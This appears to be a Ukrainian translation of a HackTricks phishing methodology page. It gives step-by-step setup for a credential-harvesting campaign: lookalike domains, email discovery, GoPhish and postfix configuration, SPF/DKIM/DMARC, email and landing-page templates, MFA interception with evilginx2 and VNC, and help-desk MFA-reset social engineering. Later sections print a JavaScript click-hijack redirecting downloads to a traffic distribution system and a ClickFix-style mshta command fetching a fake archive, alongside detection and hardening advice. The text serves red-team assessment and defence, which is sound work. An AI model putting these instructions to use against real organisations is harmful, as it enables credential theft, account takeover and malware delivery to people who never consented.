# <span class="translation-source-anchor" id="phishing-methodology"></span>Методологія фішингу

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Методологія

1. Збір даних про жертву
   1. Виберіть **домен жертви**.
   2. Виконайте базову розвідку вебресурсів: **знайдіть портали входу** , якими користується жертва, і **вирішіть** , який із них ви будете **імітувати**.
   3. Скористайтеся **OSINT** , щоб **знайти адреси електронної пошти**.
2. Підготуйте середовище
   1. **Придбайте домен** , який використовуватимете для оцінювання фішингової вразливості
   2. **Налаштуйте записи** , пов’язані з поштовою службою (SPF, DMARC, DKIM, rDNS)
   3. Налаштуйте VPS за допомогою **gophish**
3. Підготуйте кампанію
   1. Підготуйте **шаблон електронного листа**
   2. Підготуйте **вебсторінку** для викрадення облікових даних
4. Запустіть кампанію!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Згенеруйте схожі назви доменів або придбайте домен із доброю репутацією

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Методи варіювання назв доменів

- **Ключове слово**: назва домену **містить** важливе **ключове слово** з оригінального домену (наприклад, zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Піддомен із дефісом**: замініть **крапку на дефіс** у піддомені (наприклад, www-zelster.com).
- **Новий домен верхнього рівня**: той самий домен із **новим доменом верхнього рівня** (наприклад, zelster.org)
- **Гомогліф**: **замініть** літеру в назві домену на **візуально схожу літеру** (наприклад, zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Перестановка:** **поміняйте місцями дві літери** в назві домену (наприклад, zelsetr.com).
- **Однина/множина**: додайте або приберіть «s» у кінці назви домену (наприклад, zeltsers.com).
- **Пропуск**: **приберіть одну** з літер у назві домену (наприклад, zelser.com).
- **Повторення:** **повторіть одну** з літер у назві домену (наприклад, zeltsser.com).
- **Заміна**: подібно до гомогліфа, але менш непомітна. Замінюється одна з літер у доменному імені, можливо, на літеру, розташовану поруч з оригінальною на клавіатурі (наприклад, zektser.com).
- **Піддомен**: у доменне ім’я додається **крапка** (наприклад, ze.lster.com).
- **Вставлення**: у доменне ім’я **вставляється літера** (наприклад, zerltser.com).
- **Відсутня крапка**: до доменного імені додається домен верхнього рівня (наприклад, zelstercom.com).

**Автоматизовані інструменти**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Вебсайти**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Перевертання бітів

Існує **ймовірність того, що деякі збережені біти або біти, що передаються, можуть автоматично змінити значення** через різні чинники, як-от сонячні спалахи, космічні промені або апаратні помилки.

Коли це поняття **застосовується до DNS-запитів**, можливо, що **доменне ім’я, отримане DNS-сервером** , відрізнятиметься від початково запитаного.

Наприклад, зміна одного біта в домені "windows.com" може перетворити його на "windnws.com".

Зловмисники можуть **скористатися цим, зареєструвавши кілька доменів із перевернутими бітами** , подібних до домену жертви. Вони прагнуть перенаправити легітимних користувачів на власну інфраструктуру.

Докладніше читайте [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Придбайте домен із хорошою репутацією

Можна пошукати на [https://www.expireddomains.net/](https://www.expireddomains.net) домен із завершеним терміном реєстрації, який можна використати.\
Щоб переконатися, що домен із завершеним терміном реєстрації, який ви збираєтеся придбати, **вже має хороші показники SEO** , перевірте, як він класифікується в:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Пошук адрес електронної пошти

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100% безкоштовно)
- [https://phonebook.cz/](https://phonebook.cz) (100% безкоштовно)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Щоб **знайти більше** дійсних адрес електронної пошти або **перевірити знайдені раніше** , можна спробувати перебором визначити їх на SMTP-серверах жертви. [Дізнайтеся тут, як перевіряти та знаходити адреси електронної пошти](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Крім того, не забувайте: якщо користувачі **використовують вебпортал для доступу до своєї пошти**, можна перевірити, чи вразливий він до **перебору імен користувачів**, і за можливості скористатися цією вразливістю.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Налаштування GoPhish

### <span class="translation-source-anchor" id="installation"></span>Встановлення

Завантажити його можна з [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Завантажте й розпакуйте його в `/opt/gophish` і запустіть `/opt/gophish/gophish`\
У виводі буде вказано пароль для облікового запису адміністратора на порту 3333. Тож підключіться до цього порту й скористайтеся цими обліковими даними, щоб змінити пароль адміністратора. Можливо, знадобиться перенаправити цей порт на локальний комп’ютер:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Налаштування

**Налаштування сертифіката TLS**

Перш ніж переходити до цього кроку, ви маєте **вже придбати домен** , який збираєтеся використовувати, і він має **вказувати** на **IP-адресу VPS** , де ви налаштовуєте **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Налаштування пошти**

Почніть установлення: `apt-get install postfix`

Потім додайте домен до таких файлів:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Також змініть ці змінні у файлі `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Нарешті, змініть файли **`/etc/hostname`** і **`/etc/mailname`** , указавши назву свого домену, а потім **перезапустіть VPS.**

Тепер створіть **DNS-запис A** для `mail.<domain>`, що вказуватиме на **IP-адресу** VPS, і запис **DNS MX** , що вказуватиме на `mail.<domain>`

Тепер перевірмо надсилання електронного листа:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Налаштування Gophish**

Зупиніть роботу gophish і налаштуймо його.\
Змініть `/opt/gophish/config.json` так, як показано нижче (зверніть увагу на використання https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Налаштування служби gophish**

Щоб створити службу gophish, яка автоматично запускатиметься й керуватиметься як служба, створіть файл `/etc/init.d/gophish` із таким вмістом:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Завершіть налаштування служби та перевірте її роботу:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Налаштування поштового сервера й домену

### <span class="translation-source-anchor" id="wait--be-legit"></span>Зачекайте й дійте легально

Чим довше існує домен, тим менша ймовірність, що його листи потраплятимуть до спаму. Тому перед оцінюванням фішингової стійкості варто зачекати якомога довше (принаймні 1 тиждень). Крім того, якщо розмістити на сайті сторінку про галузь із доброю репутацією, це позитивно вплине на репутацію домену.

Зауважте, що навіть якщо доведеться чекати тиждень, налаштувати все інше можна вже зараз.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Налаштування зворотного DNS-запису (rDNS)

Налаштуйте запис rDNS (PTR), який зіставлятиме IP-адресу VPS із доменним ім’ям.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Запис SPF (Sender Policy Framework)

Потрібно **налаштувати SPF-запис для нового домену**. Якщо ви не знаєте, що таке SPF-запис, [**прочитайте цю сторінку**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Ви можете скористатися [https://www.spfwizard.net/](https://www.spfwizard.net), щоб згенерувати політику SPF (використайте IP-адресу VPS-сервера).

![Форма SPF Wizard для створення SPF-запису для фішингового домену](<../../images/image (1037).png>)

Цей вміст потрібно вказати в TXT-записі домену:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Запис автентифікації, звітності та відповідності домену (DMARC)

Потрібно **налаштувати DMARC-запис для нового домену**. Якщо ви не знаєте, що таке DMARC-запис, [**прочитайте цю сторінку**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Потрібно створити новий DNS TXT-запис для хоста `_dmarc.<domain>` з таким вмістом:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Пошта з ідентифікацією на основі доменних ключів (DKIM)

Потрібно **налаштувати DKIM для нового домену**. Якщо ви не знаєте, що таке DKIM-запис, [**прочитайте цю сторінку**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Цей посібник ґрунтується на: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Потрібно об’єднати обидва значення B64, які генерує ключ DKIM:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Перевірте оцінку конфігурації електронної пошти

Це можна зробити за допомогою [https://www.mail-tester.com/](https://www.mail-tester.com)\
Просто перейдіть на сторінку й надішліть листа на вказану там адресу:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Також можна **перевірити конфігурацію електронної пошти** , надіславши листа на адресу `check-auth@verifier.port25.com` і **прочитавши відповідь** (для цього потрібно **відкрити** порт **25** і переглянути відповідь у файлі _/var/mail/root_ якщо ви надсилаєте листа від імені користувача root).\
Переконайтеся, що ви пройшли всі перевірки:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Також можна надіслати **повідомлення на контрольовану вами адресу Gmail** й перевірити **заголовки листа** у папці «Вхідні» Gmail: у полі заголовка `Authentication-Results` має бути `dkim=pass`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>​Видалення зі списку Spamhouse Blacklist

Сторінка [www.mail-tester.com](https://www.mail-tester.com) може показати, чи блокує Spamhouse ваш домен. Подати запит на видалення домену/IP-адреси можна тут: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Видалення зі списку Microsoft Blacklist

​​Подати запит на видалення домену/IP-адреси можна на сторінці [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Створення та запуск кампанії GoPhish

### <span class="translation-source-anchor" id="sending-profile"></span>Профіль відправника

- Вкажіть **назву для ідентифікації** профілю відправника
- Виберіть, з якого облікового запису надсилатимете фішингові листи. Варіанти: _noreply, support, servicedesk, salesforce..._
- Можна залишити ім’я користувача й пароль порожніми, але обов’язково встановіть прапорець «Ігнорувати помилки сертифіката»

![Створення та запуск кампанії GoPhish — профіль надсилання: можна залишити ім’я користувача й пароль порожніми, але обов’язково встановіть прапорець «Ігнорувати помилки сертифіката»](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Рекомендується скористатися функцією «**Надіслати тестовий лист**», щоб перевірити, чи все працює.\
> Раджу **надсилати тестові листи на адреси 10min mail** , щоб під час тестування не потрапити до чорного списку.

### <span class="translation-source-anchor" id="email-template"></span>Шаблон листа

- Укажіть **назву для ідентифікації** шаблону
- Потім укажіть **тему** (нічого незвичного — просто те, що можна очікувати побачити у звичайному листі)
- Переконайтеся, що встановлено прапорець «**Додати зображення для відстеження**»
- Напишіть **шаблон листа** (можна використовувати змінні, як у прикладі нижче):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Зверніть увагу: **щоб підвищити довіру до листа**, рекомендується використати підпис із листа клієнта. Варіанти:

- Надішліть лист на **неіснуючу адресу** та перевірте, чи є підпис у відповіді.
- Знайдіть **загальнодоступні адреси** , наприклад info@ex.com, press@ex.com або public@ex.com, надішліть їм листа й дочекайтеся відповіді.
- Спробуйте зв’язатися з **однією з виявлених дійсних адрес** і дочекайтеся відповіді

![Профіль надсилання — шаблон листа: спробуйте зв’язатися з однією з виявлених дійсних адрес і дочекайтеся відповіді](<../../images/image (80).png>)

> [!TIP]
> У шаблон листа також можна **вкладати файли для надсилання**. Якщо ви також хочете викрадати NTLM-виклики за допомогою спеціально підготовлених файлів або документів, [прочитайте цю сторінку](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Цільова сторінка

- Укажіть **назву**
- **Напишіть HTML-код** вебсторінки. Зверніть увагу, що вебсторінки можна **імпортувати** .
- Установіть прапорці **Збирати надіслані дані** та **Збирати паролі**
- Налаштуйте **переспрямування**

![Шаблон листа — цільова сторінка: установіть прапорці «Збирати надіслані дані» та «Збирати паролі»](<../../images/image (826).png>)

> [!TIP]
> Зазвичай потрібно змінити HTML-код сторінки й протестувати її локально (можливо, за допомогою сервера Apache) **доки результат вас не задовольнить.** Потім вставте цей HTML-код у поле.\
> Зверніть увагу: якщо для HTML потрібні **статичні ресурси** (наприклад, файли CSS і JS), їх можна зберегти в _**/opt/gophish/static/endpoint**_ а потім отримати до них доступ за адресою _**/static/\<filename>**_

> [!TIP]
> Для переспрямування можна **переспрямувати користувачів на справжню головну вебсторінку** жертви або, наприклад, на _/static/migration.html_ , додати **індикатор завантаження (**[**https://loading.io/**](https://loading.io)**) на 5 секунд, а потім повідомити, що процес завершився успішно**.

### <span class="translation-source-anchor" id="users--groups"></span>Користувачі та групи

- Укажіть назву
- **Імпортуйте дані** (зверніть увагу: щоб скористатися шаблоном для цього прикладу, потрібні ім’я, прізвище та адреса електронної пошти кожного користувача)

![Цільова сторінка — Користувачі та групи: імпортуйте дані (зверніть увагу: щоб скористатися шаблоном для цього прикладу, потрібні ім’я, прізвище та адреса електронної пошти кожного користувача)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Кампанія

Нарешті, створіть кампанію, вибравши назву, шаблон електронного листа, цільову сторінку, URL-адресу, профіль надсилання та групу. Зверніть увагу, що URL-адреса буде посиланням, яке надішлють жертвам.

Зверніть увагу: **профіль надсилання дає змогу надіслати тестовий лист, щоб побачити, як виглядатиме готовий фішинговий лист**:

![Користувачі та групи — Кампанія: зверніть увагу, що профіль надсилання дає змогу надіслати тестовий лист, щоб побачити, як виглядатиме готовий фішинговий лист](<../../images/image (192).png>)

Коли все буде готово, просто запустіть кампанію!

## <span class="translation-source-anchor" id="website-cloning"></span>Клонування вебсайту

Якщо з якоїсь причини ви хочете клонувати вебсайт, перегляньте цю сторінку:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Принада з відновленням сертифіката, керована через C2, на скомпрометованому сайті

Впроваджений JavaScript на легітимному сайті може обмежити приманку типу «водопій» відвідувачами Windows і цільовим хостом, а потім опитати кінцеву точку оператора, перш ніж замінити сторінку. В одному зі спостережуваних сценаріїв `GET /image-check?t=<datetime>` сервер відбирав відвідувачів за IP-адресою та геолокацією: **HTTP 200 залишав справжню сторінку**, а за відсутності відповіді її замінювало локалізоване підроблене попередження Chrome про сертифікат. Це заміна сторінки на боці клієнта, а не помилка TLS у браузері; гілка зі недоступним C2 і є приманкою, тож невдала перевірка не залишає сторінку без змін.<sup>[[16]](#references)</sup>

Кнопка попередження **Install certificate** надсилала `POST /report-url` із JSON, що містив `window.location.href`, і запускала завантаження MSI. Для інсталятора все одно потрібно було, щоб користувач запустив його. Після виконання бекдор надсилав `/register-ip`; під час наступних відвідувань цього хоста сервер міг повернути відповідь для звичайної сторінки. Три запити дають змогу розрізнити вибір відвідувача, клік і виконання; саме завантаження не доводить, що інсталятор запустили.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Документи й файли з бекдором

Під час деяких фішингових тестів (переважно для Red Team) вам також може знадобитися **надсилати файли з певним типом бекдору** (можливо, C2 або щось, що спричинить автентифікацію).\
Приклади наведено на цій сторінці:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Фішинг MFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Через проксі MitM

Попередня атака досить хитра: ви підробляєте справжній вебсайт і збираєте інформацію, яку вводить користувач. На жаль, якщо користувач не ввів правильний пароль або якщо застосунок, який ви підробили, налаштовано на двофакторну автентифікацію (2FA), **ця інформація не дасть вам змоги видати себе за користувача, якого ви ошукали**.

Саме тут стають у пригоді такі інструменти, як [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) і [**muraena**](https://github.com/muraenateam/muraena). Цей інструмент дає змогу здійснити атаку типу MitM. Загалом атака відбувається так:

1. Ви **підробляєте форму входу** справжньої вебсторінки.
2. Користувач **надсилає** свої **облікові дані** на вашу фальшиву сторінку, а інструмент надсилає їх на справжню вебсторінку, **перевіряючи, чи працюють ці облікові дані**.
3. Якщо для облікового запису налаштовано **2FA**, сторінка MitM запросить код, і щойно **користувач його введе** , інструмент надішле його на справжню вебсторінку.
4. Щойно користувач пройде автентифікацію, ви (як зловмисник) **перехопите облікові дані, код 2FA, файли cookie та будь-яку інформацію** з усіх взаємодій, які відбуватимуться під час атаки MitM.

### <span class="translation-source-anchor" id="via-vnc"></span>Через VNC

А що, як замість **надсилання жертви на шкідливу сторінку** , яка виглядає так само, як оригінальна, спрямувати її до **сеансу VNC із браузером, підключеним до справжньої вебсторінки**? Ви зможете бачити, що вона робить, викрасти пароль, використаний MFA, файли cookie...\
Це можна зробити за допомогою [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Виявлення виявлення

Очевидно, один із найкращих способів зрозуміти, чи вас викрили, — **перевірити свій домен у чорних списках**. Якщо він там є, значить, ваш домен якимось чином розпізнали як підозрілий.\
Один із простих способів перевірити, чи є ваш домен у будь-якому чорному списку, — скористатися [https://malwareworld.com/](https://malwareworld.com)

Однак є й інші способи дізнатися, чи **жертва активно шукає підозрілу фішингову діяльність у мережі** , як пояснено в:


{{#ref}}
detecting-phising.md
{{#endref}}

Можна **придбати домен із дуже схожою назвою** на домен жертви **та/або згенерувати сертифікат** для **піддомену** домену під вашим контролем, **що містить** **ключове слово** з домену жертви. Якщо **жертва** виконає з ними будь-яку **взаємодію через DNS або HTTP** , ви дізнаєтеся, що **вона активно шукає** підозрілі домени, і вам доведеться діяти дуже непомітно.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Оцінювання фішингу

Скористайтеся [**Phishious** ](https://github.com/Rices/Phishious), щоб оцінити, чи потрапить ваш лист до папки зі спамом, чи його заблокують, чи він успішно дійде до адресата.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Компрометація особистості через інтенсивну взаємодію (скидання MFA через службу підтримки)

Сучасні групи зловмисників дедалі частіше повністю відмовляються від фішингових листів і **безпосередньо атакують робочий процес служби підтримки / відновлення доступу до облікового запису** , щоб обійти MFA.  Атака повністю працює за принципом «living-off-the-land»: отримавши дійсні облікові дані, зловмисник переходить до інших систем за допомогою вбудованих адміністративних засобів — шкідливе ПЗ не потрібне.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Хід атаки
1. Збір даних про жертву 
   * Збирайте особисті й корпоративні дані з LinkedIn, витоків даних, відкритих репозиторіїв GitHub тощо.  
   * Визначте особи високої цінності (керівники, ІТ-фахівці, фінансисти) та з’ясуйте **точний порядок дій служби підтримки** для скидання пароля / MFA.
2. Соціальна інженерія в реальному часі  
   * Зателефонуйте до служби підтримки або зв’яжіться з нею через Teams чи чат, видаючи себе за цільову особу (часто використовуючи **підміну номера абонента** або **клонування голосу**).  
   * Надайте зібрані раніше персональні дані, щоб пройти перевірку особи за контрольними запитаннями.  
   * Переконайте працівника **скинути секрет MFA** або виконати **перенесення SIM-картки** на зареєстрований номер мобільного телефону.
3. Негайні дії після отримання доступу (у реальних випадках — ≤60 хв)  
   * Закріпіться в системі через будь-який вебпортал SSO.  
   * Перелічіть об’єкти AD / AzureAD за допомогою вбудованих засобів (без розміщення виконуваних файлів):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Горизонтальне переміщення за допомогою **WMI**, **PsExec** або легітимних агентів **RMM** , уже внесених до списку дозволених у середовищі.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Виявлення й усунення
* Вважайте відновлення облікових даних службою підтримки **привілейованою операцією** — вимагайте посиленої автентифікації та схвалення керівника.
* Розгорніть правила **виявлення загроз і реагування на них для ідентичностей (ITDR)** / **UEBA** , які сповіщатимуть про:  
  * Зміну методу MFA та автентифікацію з нового пристрою / з нової геолокації.  
  * Негайне підвищення привілеїв того самого суб’єкта (користувач → адміністратор).  
* Записуйте дзвінки до служби підтримки та вимагайте **зворотного дзвінка на вже зареєстрований номер** перед будь-яким скиданням.
* Упровадьте **доступ Just-In-Time (JIT) / привілейований доступ** , щоб щойно скинуті облікові записи **не** отримували автоматично токени з високими привілеями.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Масштабні кампанії з використанням обману — SEO-отруєння та «ClickFix»
Звичайні кіберзлочинні угруповання компенсують витрати на цільові операції масовими атаками, перетворюючи **пошукові системи та рекламні мережі на канал доставки** шкідливого ПЗ.<sup>[[6]](#references)</sup>

1. **SEO-отруєння / шкідлива реклама** виводять фальшивий результат, наприклад `chromium-update[.]site`, на перше місце серед пошукових оголошень.
2. Жертва завантажує невеликий **завантажувач першого етапу** (часто JS/HTA/ISO). Приклади, зафіксовані Unit 42:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Завантажувач викрадає файли cookie браузера та бази даних облікових даних, а потім завантажує **прихований завантажувач** , який *у реальному часі* вирішує, що розгорнути:
   * RAT (наприклад, AsyncRAT, RustDesk)
   * програма-вимагач / вайпер
   * компонент закріплення в системі (ключ Run у реєстрі та заплановане завдання)

### <span class="translation-source-anchor" id="hardening-tips"></span>Поради з посилення захисту
* Блокуйте щойно зареєстровані домени та застосовуйте **розширену фільтрацію DNS / URL** як до *пошукової реклами* , так і до електронної пошти.
* Обмежте встановлення програмного забезпечення підписаними пакетами MSI / Store; забороніть виконання `HTA`, `ISO`, `VBS` за допомогою політик.
* Відстежуйте дочірні процеси браузерів, які запускають інсталятори:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Шукайте LOLBins, якими часто зловживають завантажувачі першого етапу (наприклад, `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Перехоплення натискань кнопки завантаження з перенаправленням через TDS
Деякі фальшиві портали програмного забезпечення залишають видимий `href` для завантаження, що вказує на **справжню** URL-адресу випуску на GitHub, але перехоплюють **першу** взаємодію користувача за допомогою JavaScript і натомість спрямовують жертву до ланцюжка **системи розподілу трафіку (TDS)** .<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Основні ознаки:
- Зазвичай перехоплювач спрацьовує у **фазі захоплення** (`true`) на `document`, тому спрацьовує раніше за обробники сайту.
- У Chrome часто використовують `mousedown` замість `click`, щоб прив’язати перенаправлення до дійсного **жесту користувача** й підвищити шанси обійти блокувальник спливних вікон.
- Деякі варіанти заздалегідь відкривають `about:blank` або імітують натискання `<a target="_blank">`, а URL-адресу TDS призначають лише згодом.
- Обмеження на боці браузера зазвичай зберігаються в `localStorage`, тому **перше натискання** може спрямувати на шкідливе ПЗ, тоді як після оновлення сторінки чи повторних спроб відкриється безпечне на вигляд видиме посилання.
- TDS може фільтрувати трафік за реферером, доменом входу, GEO, відбитком браузера/пристрою, перевірками на VPN/дата-центр, контекстом натискання та лічильниками сеансів, через що повторне відтворення аналітиками дає нестабільні результати.

Рекомендації для захисників:
- Порівнюйте **відображуваний** `href` із **фактичною** ціллю переходу, що формується під час натискання.
- Шукайте обробники `document.addEventListener(..., true)`, які викликають і `preventDefault()`, і `stopImmediatePropagation()` разом із `window.open`, `about:blank` або імітацією натискання на якір.
- Вважайте кластери щойно зареєстрованих доменів для завантаження програмного забезпечення, які завантажують одну й ту саму стадію CloudFront/JS, високосигнальним шаблоном SEO-отруєння/TDS.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix із фальшивих сторінок перевірки та завантаження LOLBAS, замасковані під архіви
Деякі гілки TDS завершуються фальшивою сторінкою перевірки (у стилі Cloudflare/IUAM), яка вказує жертві запустити довірений виконуваний файл Windows, наприклад:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` виконує **HTA/VBScript на початку відповіді**, навіть якщо URL видає себе за архів `.7z`; додані в кінець архівні дані можуть бути лише приманкою.
- Наступні етапи часто й надалі маскуються під інший тип файлу (`.rtf` для PowerShell, `.asar` для Python, ZIP-архіви з доповненими бінарними файлами), а потім переходять до **ручного відображення PE / виконання в пам’яті**.
